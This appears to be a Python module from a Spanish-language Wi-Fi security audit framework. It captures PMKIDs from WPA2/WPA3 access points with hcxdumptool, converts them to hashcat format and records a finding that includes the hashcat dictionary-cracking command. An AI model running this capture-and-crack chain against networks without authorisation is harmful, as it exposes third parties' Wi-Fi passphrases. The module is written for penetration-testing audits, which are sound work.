"""
modules/encryption/pmkid_capture.py
OWISAM-TS-002 (Adaptado) — Captura de PMKID sin cliente activo.

El ataque PMKID (Steube, 2018) obtiene el identificador de sesión
directamente del primer frame EAPOL enviado por el AP, sin necesidad
de que ningún cliente esté conectado. Pasos:
  1. hcxdumptool captura el PMKID en formato pcapng.
  2. hcxpcapngtool convierte el pcapng a formato hashcat (-m 22000).
  3. Se registra el hallazgo con la ruta del archivo resultante.
"""

import os
import time
import subprocess
import shutil
from core.base_module import BaseModule
from config.settings import HCXDUMPTOOL, HCXPCAPNGTOOL, TIMEOUT_PMKID


class PMKIDCaptureModule(BaseModule):
    control_id = "OWISAM-TS-002b"
    name       = "Captura de PMKID (hcxdumptool)"

    def run(self):
        if not shutil.which(HCXDUMPTOOL):
            self.logger.warning(
                "[!] hcxdumptool no encontrado. "
                "Instala con: sudo apt install hcxdumptool hcxtools"
            )
            return

        targets = [
            n for n in self.report.networks
            if "WPA2" in n.security or "WPA3" in n.security
        ]
        if self.bssid:
            targets = [n for n in targets if n.bssid.upper() == self.bssid.upper()]

        if not targets:
            self.logger.info("[*] No hay redes WPA2/WPA3 para captura de PMKID.")
            return

        for net in targets:
            self.logger.info(f"[*] Capturando PMKID: {net.essid} ({net.bssid})")
            self._capture_pmkid(net)

    # ──────────────────────────────────────────────────────────────────────
    def _capture_pmkid(self, net):
        pcapng = os.path.join(self.output_dir, f"{net.essid}.pcapng")
        hashcat_file = os.path.join(self.output_dir, f"{net.essid}.hc22000")

        # Crear filtro por BSSID (formato hcxdumptool: MAC sin separadores)
        bssid_filter = net.bssid.replace(":", "").lower()
        filter_file  = os.path.join(self.output_dir, f"{net.essid}_filter.txt")
        with open(filter_file, "w") as f:
            f.write(bssid_filter + "\n")

        cmd = [
            HCXDUMPTOOL,
            f"--interface={self.interface}",
            f"--write={pcapng}",
            f"--filterlist_ap={filter_file}",
            "--filtermode=2",
            "--enable_status=3",
        ]
        proc = subprocess.Popen(
            cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
        )
        time.sleep(TIMEOUT_PMKID)
        proc.terminate()
        proc.wait()

        if not os.path.exists(pcapng) or os.path.getsize(pcapng) == 0:
            self.add_finding(
                "INFO",
                f"PMKID no capturado: {net.essid}",
                "No se obtuvo respuesta del AP en el tiempo disponible.",
                network=net.bssid,
            )
            return

        # Convertir a formato hashcat
        out, err, rc = self.cmd(
            [HCXPCAPNGTOOL, "-o", hashcat_file, pcapng],
            timeout=30,
        )

        pmkid_found = os.path.exists(hashcat_file) and os.path.getsize(hashcat_file) > 0
        if pmkid_found:
            self.add_finding(
                "MEDIO",
                f"PMKID capturado: {net.essid}",
                f"PMKID obtenido para '{net.essid}' ({net.bssid}) sin cliente activo. "
                f"Archivo hashcat: {hashcat_file}. "
                "Usar con: hashcat -m 22000 -a 0 {archivo} wordlist.txt",
                network=net.bssid,
            )
        else:
            self.add_finding(
                "INFO",
                f"PMKID no extraíble: {net.essid}",
                "El pcapng no contiene un PMKID válido. "
                "Puede que el AP tenga la función deshabilitada.",
                network=net.bssid,
            )
